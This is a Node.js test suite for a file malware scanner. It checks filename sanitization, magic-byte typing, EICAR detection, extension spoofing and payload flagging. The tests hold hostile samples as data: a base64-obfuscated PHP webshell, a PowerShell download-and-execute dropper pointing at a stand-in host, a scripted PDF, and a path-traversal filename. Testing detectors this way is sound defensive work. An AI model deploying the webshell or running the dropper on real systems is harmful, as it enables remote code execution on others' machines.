const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('crypto');

const {
  createFileMalwareScanner,
  detectMagicType,
  calculateShannonEntropy,
  sanitizeFilename,
  EICAR_SIGNATURE,
} = require('../src/threat-intel/file-scanner');

test('sanitizeFilename strips traversal and illegal characters safely', () => {
  assert.equal(sanitizeFilename('../../etc/passwd'), 'passwd');
  assert.equal(sanitizeFilename('bad<file>:name?.exe'), 'bad_file__name_.exe');
});

test('detectMagicType identifies PE, ELF, PDF, and PNG magic bytes', () => {
  assert.equal(detectMagicType(Buffer.from('MZ\x90\x00test')).category, 'executable');
  assert.equal(detectMagicType(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02])).category, 'executable');
  assert.equal(detectMagicType(Buffer.from('%PDF-1.7\n')).category, 'pdf');
  assert.equal(detectMagicType(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a])).category, 'image');
});

test('createFileMalwareScanner classifies clean text and PNG files as Clean', () => {
  const scanner = createFileMalwareScanner();
  const cleanTxt = scanner.scanBuffer({
    filename: 'readme.txt',
    buffer: Buffer.from('Hello SecurePage! This is a benign release note.\n', 'utf8'),
  });
  assert.equal(cleanTxt.verdict, 'Clean');
  assert.equal(cleanTxt.score, 100);
  assert.equal(cleanTxt.stats.malicious, 0);
  assert.equal(cleanTxt.stats.suspicious, 0);

  const cleanPng = scanner.scanBuffer({
    filename: 'logo.png',
    buffer: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00]),
  });
  assert.equal(cleanPng.verdict, 'Clean');
  assert.equal(cleanPng.detectedType, 'PNG Image');
});

test('createFileMalwareScanner detects 68-byte EICAR malware test signature & hash', () => {
  const scanner = createFileMalwareScanner();
  const res = scanner.scanBuffer({
    filename: 'eicar.com.txt',
    buffer: Buffer.from(EICAR_SIGNATURE, 'utf8'),
  });
  assert.equal(res.verdict, 'Malicious');
  assert.equal(res.sha256, '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f');
  assert.equal(res.md5, '44d88612fea8a8f36de82e1278abb02f');
  assert.ok(res.stats.malicious >= 1);
  assert.ok(res.detections.some((d) => /EICAR/i.test(d.name)));
});

test('createFileMalwareScanner flags disguised .pdf executable spoofing and double extension as Malicious', () => {
  const scanner = createFileMalwareScanner();
  const spoofedPdf = scanner.scanBuffer({
    filename: 'invoice.pdf',
    buffer: Buffer.from('MZ\x90\x00\x03\x00This program cannot be run in DOS mode'),
  });
  assert.equal(spoofedPdf.verdict, 'Malicious');
  assert.ok(spoofedPdf.detections.some((d) => /Extension Spoofing/i.test(d.name)));

  const doubleExt = scanner.scanBuffer({
    filename: 'statement.pdf.exe',
    buffer: Buffer.from('MZ\x90\x00fake binary'),
  });
  assert.equal(doubleExt.verdict, 'Malicious');
  assert.ok(doubleExt.detections.some((d) => /Double-Extension/i.test(d.name)));
});

test('createFileMalwareScanner flags PHP webshell and PowerShell dropper payloads as Malicious', () => {
  const scanner = createFileMalwareScanner();
  const phpRes = scanner.scanBuffer({
    filename: 'shell.php',
    buffer: Buffer.from('<?php eval(base64_decode("c3lzdGVtKCRfR0VUWydjbWQnXSk7")); ?>', 'utf8'),
  });
  assert.equal(phpRes.verdict, 'Malicious');
  assert.ok(phpRes.detections.some((d) => /PHP Webshell/i.test(d.name)));

  const psRes = scanner.scanBuffer({
    filename: 'update.ps1',
    buffer: Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://bad.example/p.ps1")', 'utf8'),
  });
  assert.equal(psRes.verdict, 'Malicious');
  assert.ok(psRes.detections.some((d) => /PowerShell Dropper/i.test(d.name)));
});

test('createFileMalwareScanner flags PDF with JavaScript/OpenAction and packed high-entropy binary as Suspicious', () => {
  const scanner = createFileMalwareScanner();
  const pdfRes = scanner.scanBuffer({
    filename: 'form.pdf',
    buffer: Buffer.from('%PDF-1.5\n1 0 obj << /OpenAction 2 0 R /JavaScript (app.alert(1)) >> endobj\n', 'utf8'),
  });
  assert.equal(pdfRes.verdict, 'Suspicious');
  assert.ok(pdfRes.detections.some((d) => /PDF Contains Embedded Scripts/i.test(d.name)));

  const randomPayload = Buffer.concat([
    Buffer.from('MZ'),
    crypto.randomBytes(1024),
  ]);
  const packedExe = scanner.scanBuffer({
    filename: 'packed.exe',
    buffer: randomPayload,
  });
  assert.equal(packedExe.verdict, 'Suspicious');
  assert.ok(packedExe.entropy >= 7.2);
  assert.ok(calculateShannonEntropy(randomPayload) >= 7.2);
});

test('createFileMalwareScanner throws clear error on empty buffer', () => {
  const scanner = createFileMalwareScanner();
  assert.throws(() => scanner.scanBuffer({ filename: 'empty.txt', buffer: Buffer.alloc(0) }), /empty/i);
});
